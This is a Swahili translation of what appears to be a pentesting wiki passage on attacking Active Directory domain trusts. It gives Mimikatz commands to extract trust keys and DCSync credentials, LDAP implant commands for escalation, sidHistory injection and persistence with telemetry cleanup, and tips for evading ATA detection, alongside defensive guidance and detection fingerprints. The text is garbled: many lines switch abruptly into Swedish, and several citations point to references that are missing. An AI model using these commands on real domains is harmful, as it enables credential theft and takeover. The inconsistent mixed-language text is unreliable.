Katika hali ya kawaida, ikiwa mtumiaji anataka kufikia huduma katika **kikoa kinachoaminika**, lazima kwanza aombe tiketi maalum inayojulikana kama **TGT ya baina ya maeneo** kutoka kwa DC ya kikoa chake mwenyewe. TGT hii husimbwa kwa kutumia **ufunguo** wa pamoja ambao vikoa vyote viwili vimekubaliana kuutumia. Kisha mtumiaji huwasilisha TGT hii kwa **DC ya kikoa kinachoaminika** ili kupata tiketi ya huduma (**TGS**). Baada ya DC ya kikoa kinachoaminika kuthibitisha kwa mafanikio TGT ya baina ya maeneo, hutoa TGS, na kumpa mtumiaji ufikiaji wa huduma.

**Hatua**:

1. **Kompyuta ya mteja** katika **Kikoa 1** huanzisha mchakato kwa kutumia **hashi ya NTLM** yake kuomba **Ticket Granting Ticket (TGT)** kutoka kwa **Kidhibiti cha Kikoa (DC1)** chake.
2. DC1 hutoa TGT mpya ikiwa mteja amethibitishwa kwa mafanikio.
3. Kisha mteja huomba **tiketi ya TGT ya baina ya falme** kutoka kwa DC1, ambayo inahitajika ili kufikia rasilimali katika **Kikoa cha 2**.
4. TGT ya baina ya falme husimbwa kwa kutumia **ufunguo wa uaminifu** unaoshirikiwa kati ya DC1 na DC2 kama sehemu ya uaminifu wa kikoa wa pande mbili.
5. Mteja hupeleka TGT ya baina ya falme kwa **Kidhibiti cha Kikoa cha Kikoa cha 2 (DC2)**.
6. DC2 huthibitisha TGT ya baina ya falme kwa kutumia ufunguo wake wa uaminifu unaoshirikiwa na, ikiwa ni halali, hutoa **Huduma ya Utoaji wa Tiketi (TGS)** kwa seva iliyo katika Kikoa cha 2 ambayo mteja anataka kuifikia.
7. Hatimaye, mteja huwasilisha TGS hii kwa seva, ambayo imesimbwa kwa kutumia heshi ya akaunti ya seva, ili kupata ufikiaji wa huduma katika Kikoa cha 2.

### <span class="translation-source-anchor" id="different-trusts"></span>Aina tofauti za uaminifu

Ni muhimu kutambua kwamba **uaminifu unaweza kuwa wa upande 1 au wa pande 2**. Katika chaguo la pande 2, vikoa vyote viwili vitaaminiana, lakini katika uhusiano wa uaminifu wa **upande 1** , kikoa kimoja kitakuwa **kinachoaminiwa** na kingine kitakuwa kikoa **kinachoamini** . Katika hali ya mwisho, **utaweza tu kufikia rasilimali zilizo ndani ya kikoa kinachoamini kutoka kwenye kikoa kinachoaminiwa**.

Ikiwa Kikoa A kinaamini Kikoa B, A ndicho kikoa kinachoamini na B ndicho kinachoaminiwa. Zaidi ya hayo, katika **Kikoa A**, huu utakuwa **uaminifu wa kutoka**; na katika **Kikoa B**, utakuwa **uaminifu wa kuingia**.

**Aina tofauti za mahusiano ya uaminifu**

- **Uaminifu wa Mzazi na Mtoto**: Huu ni mpangilio wa kawaida ndani ya msitu uleule, ambapo kikoa mtoto huwa na uaminifu wa mpito wa pande mbili na kikoa chake mzazi. Kimsingi, hii inamaanisha kwamba maombi ya uthibitishaji yanaweza kupitishwa kwa urahisi kati ya mzazi na mtoto.
- **Uaminifu wa Muunganisho wa Vikoa**: Hizi huitwa "uaminifu wa mkato" na huwekwa kati ya vikoa watoto ili kuharakisha mchakato wa uelekezaji. Katika misitu changamano, marejeleo ya uthibitishaji kwa kawaida hulazimika kusafiri hadi kwenye mzizi wa msitu kisha kurudi chini hadi kwenye kikoa lengwa. Kuunda miunganisho ya vikoa hupunguza safari hii, jambo ambalo lina manufaa hasa katika mazingira yaliyoenea kijiografia.
- **Uaminifu wa Nje**: Huu huwekwa kati ya vikoa tofauti visivyohusiana na kwa asili yake hauna mpito. Kulingana na [nyaraka za Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>), uaminifu wa nje ni muhimu kwa kufikia rasilimali katika kikoa kilicho nje ya msitu wa sasa ambacho hakijaunganishwa kupitia uaminifu wa misitu. Usalama huimarishwa kwa kuchuja SID katika uaminifu wa nje.
- **Uaminifu wa Mzizi wa Mti**: Uaminifu huu huwekwa kiotomatiki kati ya kikoa cha mzizi wa msitu na mzizi wa mti mpya ulioongezwa. Ingawa haupatikani mara nyingi, uaminifu wa mzizi wa mti ni muhimu kwa kuongeza miti mipya ya vikoa kwenye msitu, na kuiwezesha kudumisha jina la kipekee la kikoa na kuhakikisha mpito wa pande mbili. Maelezo zaidi yanapatikana katika [mwongozo wa Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>).
- **Uaminifu wa Msitu**: Aina hii ya uaminifu ni uaminifu wa mpito wa pande mbili kati ya vikoa viwili vya mizizi ya misitu, na pia hutumia uchujaji wa SID ili kuimarisha hatua za usalama.
- **Uaminifu wa MIT**: Uaminifu huu huwekwa na vikoa vya Kerberos visivyo vya Windows vinavyotii [RFC4120](https://tools.ietf.org/html/rfc4120). Uaminifu wa MIT ni maalumu zaidi na unafaa kwa mazingira yanayohitaji kuunganishwa na mifumo inayotumia Kerberos nje ya mfumo ikolojia wa Windows.

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>Tofauti nyingine katika **mahusiano ya uaminifu**

- Uhusiano wa uaminifu unaweza pia kuwa **wa kupitisha uaminifu** (A inamwamini B, B inamwamini C, basi A inamwamini C) au **usiopitisha uaminifu**.
- Uhusiano wa uaminifu unaweza kusanidiwa kama **uaminifu wa pande mbili** (pande zote mbili zinaaminiana) au kama **uaminifu wa upande mmoja** (upande mmoja tu ndio unaomwamini mwingine).

### <span class="translation-source-anchor" id="attack-path"></span>Njia ya Mashambulizi

1. **Orodhesha** mahusiano ya uaminifu
2. Angalia ikiwa **mhusika mkuu wa usalama** (mtumiaji/kikundi/kompyuta) yeyote ana **ufikiaji** wa rasilimali za **kikoa kingine**, labda kupitia maingizo ya ACE au kwa kuwa mwanachama wa vikundi vya kikoa kingine. Tafuta **mahusiano kati ya vikoa** (huenda uaminifu uliundwa kwa sababu hii).
   1. Katika hali hii, kerberoast inaweza kuwa chaguo jingine.
3. **Hatarisha** **akaunti** zinazoweza **kuvukia** vikoa.

Washambuliaji wanaoweza kufikia rasilimali katika kikoa kingine hutumia mbinu kuu tatu:

- **Uanachama wa Kikundi cha Ndani**: Wahusika wakuu wanaweza kuongezwa kwenye vikundi vya ndani kwenye mashine, kama vile kikundi cha “Wasimamizi” kwenye seva, na hivyo kupata udhibiti mkubwa juu ya mashine hiyo.
- **Uanachama wa Kikundi cha Kikoa cha Nje**: Wahusika wakuu wanaweza pia kuwa wanachama wa vikundi ndani ya kikoa cha nje. Hata hivyo, ufanisi wa mbinu hii hutegemea aina ya uaminifu na upeo wa kikundi.
- **Orodha za Udhibiti wa Ufikiaji (ACL)**: Wahusika wakuu wanaweza kubainishwa katika **ACL**, hasa kama huluki katika **ACE** ndani ya **DACL**, na kupewa ufikiaji wa rasilimali mahususi. Kwa wanaotaka kuelewa kwa kina zaidi utendaji wa ACL, DACL na ACE, karatasi nyeupe yenye kichwa “[An ACE Up The Sleeve](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)” ni nyenzo yenye thamani kubwa.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>Tafuta watumiaji/vikundi vya nje vilivyo na ruhusa

Unaweza kukagua **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** ili kupata wahusika wakuu wa usalama wa kigeni katika kikoa. Hawa watakuwa watumiaji/vikundi kutoka **kikoa/msitu wa nje**.

Unaweza kukagua hili katika **Bloodhound** au kwa kutumia powerview:

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>Kupandisha haki kutoka kikoa mtoto hadi kikoa mzazi katika msitu

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

Njia nyingine za kuorodhesha uaminifu wa vikoa:

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> Kuna **funguo 2 za uaminifu**, moja ya _Mtoto --> Mzazi_ na nyingine ya _Mzazi_ --> _Mtoto_.\
> Unaweza kupata ile inayotumiwa na kikoa cha sasa kwa kutumia:
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>Uingizaji wa SID-History

Pata haki za msimamizi wa Enterprise katika kikoa mtoto/mzazi kwa kutumia vibaya uaminifu kupitia uingizaji wa SID-History:


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>Tumia vibaya Configuration NC inayoweza kuandikika

Ni muhimu kuelewa jinsi Configuration Naming Context (NC) inavyoweza kutumiwa vibaya. Configuration NC hutumika kama hazina kuu ya data ya usanidi katika msitu mzima kwenye mazingira ya Active Directory (AD). Data hii hunakiliwa kwa kila Kidhibiti cha Kikoa (DC) ndani ya msitu, huku DC zinazoweza kuandikwa zikidumisha nakala inayoweza kuandikwa ya Configuration NC. Ili kutumia fursa hii, mtu lazima awe na **haki za SYSTEM kwenye DC**, ikiwezekana DC ya kikoa tanzu.

**Unganisha GPO na tovuti ya DC ya mzizi**

Kontena la Sites katika Configuration NC lina taarifa kuhusu tovuti za kompyuta zote zilizojiunga na kikoa ndani ya msitu wa AD. Kwa kutumia haki za SYSTEM kwenye DC yoyote, washambuliaji wanaweza kuunganisha GPO na tovuti za DC za mzizi. Kitendo hiki kinaweza kuhatarisha kikoa cha mzizi kwa kurekebisha sera zinazotumika kwenye tovuti hizi.

Kwa maelezo ya kina, mtu anaweza kuchunguza utafiti kuhusu [Kukwepa Uchujaji wa SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4).<sup>[[12]](#references)</sup> Kwa utaratibu wa vitendo wa kuunganisha tovuti kutoka kwa DC mtoto, tazama [kuunganisha GPO ya tovuti katika vikoa tofauti](acl-persistence-abuse/#cross-domain-site-gpo-linking-from-a-child-dc).

**Hatarisha gMSA yoyote katika msitu**

Njia moja ya kushambulia ni kulenga gMSA zenye mamlaka ya juu ndani ya kikoa. Ufunguo wa Mzizi wa KDS, unaohitajika kukokotoa nywila za gMSA, huhifadhiwa ndani ya Configuration NC. Kwa kutumia haki za SYSTEM kwenye DC yoyote, inawezekana kufikia Ufunguo wa Mzizi wa KDS na kukokotoa nywila za gMSA yoyote katika msitu mzima.

Uchambuzi wa kina na mwongozo wa hatua kwa hatua unapatikana katika:


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

Shambulio saidizi la MSA iliyokabidhiwa (BadSuccessor – kutumia vibaya sifa za uhamishaji):


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

Utafiti mwingine wa nje: [Mashambulizi ya Golden gMSA Trust](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5).<sup>[[13]](#references)</sup>

**Shambulio la mabadiliko ya Schema**

Mbinu hii inahitaji subira, ukisubiri kuundwa kwa vipengee vipya vya AD vilivyo na mamlaka ya juu. Akiwa na haki za SYSTEM, mshambuliaji anaweza kurekebisha Schema ya AD ili kumpa mtumiaji yeyote udhibiti kamili wa madarasa yote. Hili linaweza kusababisha ufikiaji na udhibiti usioidhinishwa wa vipengee vipya vya AD vinavyoundwa.

Unaweza kupata maelezo zaidi katika [Mashambulizi ya Uaminifu kupitia Mabadiliko ya Schema](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6).<sup>[[14]](#references)</sup>

**Kutoka DA hadi EA kwa kutumia ADCS ESC5**

Athari ya kiusalama ya ADCS ESC5 inalenga udhibiti wa vipengee vya Miundombinu ya Ufunguo wa Umma (PKI) ili kuunda kiolezo cha cheti kinachowezesha uthibitishaji kama mtumiaji yeyote ndani ya msitu. Kwa kuwa vipengee vya PKI viko katika Configuration NC, kuhatarisha DC tanzu inayoweza kuandikwa huwezesha kutekeleza mashambulizi ya ESC5.

Maelezo zaidi kuhusu hili yanapatikana katika [Kutoka DA hadi EA kwa kutumia ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/).<sup>[[15]](#references)</sup> Katika hali ambapo ADCS haipo, mshambuliaji anaweza kusanidi vipengee vinavyohitajika, kama ilivyojadiliwa katika [Kupanda kutoka kwa Wasimamizi wa Kikoa Tanzu hadi kwa Wasimamizi wa Enterprise](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>Kikoa cha Msitu wa Nje - Njia Moja (Inayoingia) au cha Pande Mbili

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

Katika hali hii, **kikoa chako kinaaminika** na kikoa cha nje, hivyo kinakupa **ruhusa zisizobainishwa** juu yake. Utahitaji kubaini **ni wakuu gani wa kikoa chako wana ufikiaji gani wa kikoa cha nje** , kisha ujaribu kutumia fursa hizo:


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Kikoa cha Msitu wa Nje - Njia Moja (Inayotoka)

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

Katika hali hii, **kikoa chako** **kinaamini** baadhi ya **ruhusa** za mkuu kutoka **vikoa tofauti**.

Hata hivyo, kikoa kinapo**aminiwa** na kikoa kinachoamini, kikoa kinachoaminiwa **huunda mtumiaji** mwenye **jina linalotabirika** na kutumia **nywila ya kikoa kinachoaminiwa**. Hii inamaanisha kuwa inawezekana **kufikia mtumiaji kutoka kwenye kikoa kinachoamini ili kuingia kwenye kikoa kinachoaminiwa** , kukichunguza na kujaribu kuongeza mamlaka zaidi:


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

Njia nyingine ya kuhatarisha kikoa kinachoaminiwa ni kutafuta [**kiungo kinachoaminika cha SQL**](abusing-ad-mssql.md#mssql-trusted-links) kilichoundwa katika **mwelekeo ulio kinyume** na uaminifu wa kikoa (jambo ambalo si la kawaida sana).

Njia nyingine ya kuhatarisha kikoa kinachoaminika ni kusubiri kwenye mashine ambako **mtumiaji kutoka kikoa kinachoaminika anaweza kufikia** ili kuingia kupitia **RDP**. Kisha, mshambulizi anaweza kuingiza msimbo kwenye mchakato wa kipindi cha RDP na **kufikia kikoa asili cha mwathiriwa** kutoka hapo.\
Zaidi ya hayo, ikiwa **mwathiriwa aliunganisha diski yake kuu**, mshambulizi anaweza kutumia mchakato wa **kipindi cha RDP** kuhifadhi **milango ya nyuma** kwenye **folda ya kuanzisha ya diski kuu**. Mbinu hii inaitwa **RDPInception.**


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>Kupunguza hatari ya matumizi mabaya ya uaminifu wa vikoa

### <span class="translation-source-anchor" id="sid-filtering"></span>**Uchujaji wa SID:**

- Hatari ya mashambulizi yanayotumia sifa ya historia ya SID katika uaminifu wa misitu hupunguzwa kwa Uchujaji wa SID, ambao huwashwa kwa chaguomsingi kwenye uaminifu wote kati ya misitu. Hili linategemea dhana kwamba uaminifu wa ndani ya msitu ni salama, na kwamba msitu, badala ya kikoa, ndio mpaka wa usalama kulingana na msimamo wa Microsoft.
- Hata hivyo, kuna changamoto: uchujaji wa SID unaweza kuvuruga programu na ufikiaji wa watumiaji, na hivyo kusababisha kuzimwa mara kwa mara.

### <span class="translation-source-anchor" id="selective-authentication"></span>**Uthibitishaji Teule:**

- Kwa uaminifu wa kati ya misitu, kutumia Uthibitishaji Teule huhakikisha kwamba watumiaji kutoka misitu hiyo miwili hawathibitishwi kiotomatiki. Badala yake, ruhusa za wazi zinahitajika ili watumiaji wafikie vikoa na seva ndani ya kikoa au msitu unaoamini.
- Ni muhimu kutambua kwamba hatua hizi hazilindi dhidi ya unyonyaji wa Muktadha wa Kutaja wa Usanidi unaoweza kuandikwa (NC) au mashambulizi dhidi ya akaunti ya uaminifu.

[**Maelezo zaidi kuhusu uaminifu wa vikoa katika ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>Matumizi Mabaya ya AD kupitia LDAP kutoka kwa Vipandikizi vya Kwenye Mwenyeji

[Mkusanyiko wa LDAP BOF](https://github.com/P0142/LDAP-Bof-Collection) unatekeleza upya amri za msingi za LDAP za mtindo wa bloodyAD kama Faili za Kipengee cha Beacon za x64, zinazotekelezwa kikamilifu ndani ya kipandikizi cha kwenye mwenyeji (kwa mfano, Adaptix C2). Waendeshaji hukompili kifurushi kwa `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make`, hupakia `ldap.axs`, kisha huita `ldap <subcommand>` kutoka kwa beacon. Trafiki yote hutumia muktadha wa sasa wa usalama wa kuingia kupitia LDAP (389) ikiwa na utiaji saini/ufungaji fiche, au LDAPS (636) ikiwa na uaminifu wa kiotomatiki wa cheti; kwa hiyo, hakuna proksi za socks wala mabaki kwenye diski yanayohitajika.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>Uhesabuji wa LDAP upande wa kipandikizi

- `get-users`, `get-computers`, `get-groups`, `get-usergroups`, na `get-groupmembers` hutafsiri majina mafupi/njia za OU kuwa DN kamili na kutoa vitu husika.
- `get-object`, `get-attribute`, na `get-domaininfo` hupata sifa zozote (pamoja na vielezi vya usalama) na pia metadata ya msitu/kikoa kutoka `rootDSE`.
- `get-uac`, `get-spn`, `get-delegation`, na `get-rbcd` huonyesha moja kwa moja kutoka LDAP walengwa wa mashambulizi ya uchomaji wa nenosiri, mipangilio ya ukabidhi, na vielezi vilivyopo vya [Ukabidhi wenye Mipaka unaotegemea Rasilimali](resource-based-constrained-delegation.md).
- `get-acl` na `get-writable --detailed` huchanganua DACL ili kuorodhesha wadhamini, haki (GenericAll/WriteDACL/WriteOwner/maandishi ya sifa), na urithishaji, na hivyo kutoa walengwa wa haraka wa kupandisha haki kupitia ACL.

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>Amri za kuandika LDAP kwa ajili ya kupandisha haki na kudumisha ufikiaji

- BOF za kuunda vitu (`add-user`, `add-computer`, `add-group`, `add-ou`) humruhusu mwendeshaji kuandaa wakuu wapya au akaunti za mashine popote ambapo haki za OU zinapatikana. `add-groupmember`, `set-password`, `add-attribute`, na `set-attribute` huteka moja kwa moja walengwa mara tu haki za kuandika sifa zinapopatikana.
- Amri zinazolenga ACL kama vile `add-ace`, `set-owner`, `add-genericall`, `add-genericwrite`, na `add-dcsync` hubadilisha WriteDACL/WriteOwner kwenye kitu chochote cha AD kuwa uwezekano wa kuweka upya nywila, kudhibiti uanachama wa vikundi, au haki za urudufishaji za DCSync bila kuacha mabaki ya PowerShell/ADSI. Amri zinazolingana za `remove-*` husafisha ACE zilizodungwa.

### <span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>Uwakilishaji, uchomaji wa Kerberos na matumizi mabaya ya Kerberos

- `add-spn`/`set-spn` humwezesha papo hapo mtumiaji aliyeathiriwa kuwa rahisi kushambuliwa kwa Kerberoasting; `add-asreproastable` (kigeuzi cha UAC) humwekea alama ili ashambuliwe kwa AS-REP roasting bila kugusa nenosiri.
- Makro za uwakilishaji (`add-delegation`, `set-delegation`, `add-constrained`, `add-unconstrained`, `add-rbcd`) hubadilisha `msDS-AllowedToDelegateTo`, alama za UAC au `msDS-AllowedToActOnBehalfOfOtherIdentity` kutoka kwenye beacon, na kuwezesha njia za mashambulizi ya uwakilishaji wenye vizuizi/usio na vizuizi/RBCD, huku zikiondoa hitaji la PowerShell ya mbali au RSAT.

### <span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>Kuingiza sidHistory, kuhamisha OU na kuunda uso wa mashambulizi

- `add-sidhistory` huingiza SID zenye mamlaka ya juu kwenye historia ya SID ya principal inayodhibitiwa (tazama [Uingizaji wa SID-History](sid-history-injection.md)), na kutoa urithi wa ufikiaji kwa siri kupitia LDAP/LDAPS pekee.
- `move-object` hubadilisha DN/OU ya kompyuta au watumiaji, na kumwezesha mshambuliaji kuhamisha rasilimali chini ya haki zilizokasimiwa kabla ya kutumia `set-password`, `add-groupmember` au `add-spn`. Tazama [Kuhamisha OU na haki za kurithiwa](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions) kwa ruhusa za kuhamisha na ukaguzi wa urithi.
- Amri za uondoaji zenye wigo finyu (`remove-attribute`, `remove-delegation`, `remove-rbcd`, `remove-uac`, `remove-groupmember`, n.k.) huruhusu kurejesha mabadiliko haraka baada ya opereta kukusanya vitambulisho au kuweka mbinu ya kudumu ya ufikiaji, na hivyo kupunguza telemetry.

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD -> Azure na Azure -> AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>Baadhi ya Kinga za Jumla

[**Pata maelezo zaidi kuhusu jinsi ya kulinda vitambulisho hapa.**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**Hatua za Kujihami za Kulinda Vitambulisho**

- **Vizuizi kwa Wasimamizi wa Kikoa**: Inapendekezwa kuwa Wasimamizi wa Kikoa waruhusiwe kuingia kwenye Vidhibiti vya Kikoa pekee, na wasivitumie kwenye seva pangishi nyingine.
- **Haki za Akaunti za Huduma**: Huduma hazipaswi kuendeshwa kwa haki za Msimamizi wa Kikoa (DA) ili kudumisha usalama.
- **Kuweka Kikomo cha Muda wa Haki za Juu**: Kwa kazi zinazohitaji haki za DA, muda wake unapaswa kupunguzwa. Hili linaweza kufanywa kwa: `Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **Kupunguza hatari ya uelekezaji upya wa LDAP**: Kagua Vitambulisho vya Matukio 2889/3074/3075, kisha utekeleze utiaji saini wa LDAP pamoja na uunganishaji wa chaneli ya LDAPS kwenye vidhibiti vya kikoa/wateja ili kuzuia majaribio ya MITM/uelekezaji upya wa LDAP.

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Utambuzi wa shughuli za Impacket kwa kuchanganua sifa za kiwango cha itifaki

Ikiwa unataka kugundua mbinu za kawaida za AD, **usitegemee tu vielelezo vinavyodhibitiwa na opereta** kama vile programu tekelezi zilizopewa majina mapya, majina ya huduma, faili za muda za batch au njia za matokeo. Weka msingi wa jinsi wateja halali wa Windows wanavyounda trafiki ya [Kerberos](kerberos-authentication.md), [NTLM](../ntlm/README.md), SMB, LDAP, DCE/RPC na WMI, kisha tafuta **sifa za kipekee za utekelezaji** zinazoendelea kuwepo hata baada ya opereta kuhariri `psexec.py`, `wmiexec.py`, `dcomexec.py`, `atexec.py` au `ntlmrelayx.py`.<sup>[[8]](#references)</sup>

- **Viashiria huru vyenye uhakika mkubwa** (baada ya kuvithibitisha dhidi ya msingi wako):
  - Uthibitishaji wa DCE/RPC unaotumia `auth_context_id = 79231 + ctx_id`
  - Ujazaji wa padding ya uthibitishaji wa DCE/RPC kwa thamani ya `0xff`
  - LDAP Kerberos-bindningar som placerar en rå Kerberos `AP-REQ` direkt i SPNEGO `mechToken`
  - SMB2/3-begäranden om förhandling med ASCII-liknande värden för `ClientGuid`
  - WMI `IWbemLevel1Login::NTLMLogin` med det icke-standardiserade namnrymden `//./root/cimv2`
  - Hårdkodade Kerberos-noncevärden
- **Bättre som korrelations-/poängsättningsfunktioner**:
  - Glesa eller duplicerade Kerberos-etyplistor, ovanliga eller saknade `PA-DATA`, eller en ordning på etyper i TGS-REQ som skiljer sig från inbyggda Windows
  - NTLM Type 1-meddelanden utan versionsinformation eller Type 3-meddelanden med null-värden för värdnamn
  - NTLMSSP ghafi iliyobebwa ndani ya DCE/RPC badala ya SPNEGO, kukosekana kwa viambatisho vya uthibitishaji vya DCE/RPC, au kutolingana kwa OID za SPNEGO/Kerberos
  - Flera av dessa egenskaper från samma värd/användare/session/tidsfönster är betydligt starkare än ett enskilt svagt fält
- **Använd som berikning, inte som fristående aviseringar**:
  - Standardfilnamn, utdatavägar, slumpmässiga tjänstenamn, tillfälliga batchnamn, standardnamn för datorkonton och verktygsspecifika HTTP-/WebDAV-/RDP-/MSSQL-strängar
  - Hivi ni rahisi kwa waendeshaji kuvibadilisha na vinafaa zaidi kutumiwa kueleza kwa nini kundi linalovuka itifaki linatia shaka
- **Driftsanteckningar**:
  - Vissa av dessa signaler kräver dekrypterad trafik, [PCAP-/Zeek-tolkning](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md), ETW eller insyn på tjänstesidan
  - Validera mot Samba-/Linux-klienter, apparater och äldre programvara innan de omvandlas till aviseringar
  - Gå vidare med detektioner från berikning -> jakt -> aviseringar i takt med att du får större tilltro till baslinjen

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**Implementera vilseledningstekniker**

- Utekelezaji wa udanganyifu unahusisha kuweka mitego, kama vile watumiaji au kompyuta za chambo, zenye sifa kama vile manenosiri yasiyoisha muda wake au zilizowekwa kuwa Trusted for Delegation. Mbinu ya kina inajumuisha kuunda watumiaji wenye ruhusa mahususi au kuwaongeza kwenye makundi yenye mamlaka ya juu.<sup>[[2]](#references)</sup>
- Ett praktiskt exempel är att använda verktyg som: `Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- Mer information om hur du distribuerar vilseledningstekniker finns på [Deploy-Deception på GitHub](https://github.com/samratashok/Deploy-Deception).

### <span class="translation-source-anchor" id="identifying-deception"></span>**Identifiera vilseledning**

- **För användarobjekt**: Misstänkta tecken är atypiskt ObjectSID, få inloggningar, skapandedatum och lågt antal felaktiga lösenord.
- **Viashiria vya Jumla**: Kulinganisha sifa za vitu vinavyoweza kuwa vya chambo na sifa za vitu halisi kunaweza kufichua kutolingana. Zana kama vile [HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster) zinaweza kusaidia kutambua udanganyifu kama huo.

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**Runda detektionssystem**

- **Ukwepaji wa Utambuzi wa Microsoft ATA**:
  - **Uhesabuji wa Watumiaji**: Epuka kuhesabu vipindi kwenye Vidhibiti vya Kikoa ili kuzuia kutambuliwa na ATA.
  - **Uigaji wa Tiketi**: Kutumia funguo za **aes** kuunda tiketi husaidia kukwepa utambuzi kwa kuepuka kushusha kiwango hadi NTLM.
  - **Hujuma za DCSync**: Inashauriwa kutekeleza kutoka kwa kompyuta isiyo Kidhibiti cha Kikoa ili kuepuka kutambuliwa na ATA, kwa kuwa utekelezaji wa moja kwa moja kutoka kwa Kidhibiti cha Kikoa utasababisha arifa.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Mwongozo wa Kushambulia Mahusiano ya Uaminifu ya Kikoa](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Kughushi Mahusiano ya Uaminifu kwa Udanganyifu katika Active Directory](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [Kuanzia Msimamizi wa Kikoa hadi Msimamizi wa Biashara](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [Mkusanyiko wa LDAP BOF – Zana za LDAP za Ndani ya Kumbukumbu kwa Unyonyaji wa Active Directory](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! Kutumia Hashi za NTLM kama Orodha ya Maneno](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [Barbhack 2025 CTF (Maabara ya NetExec AD) – Maharamia](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
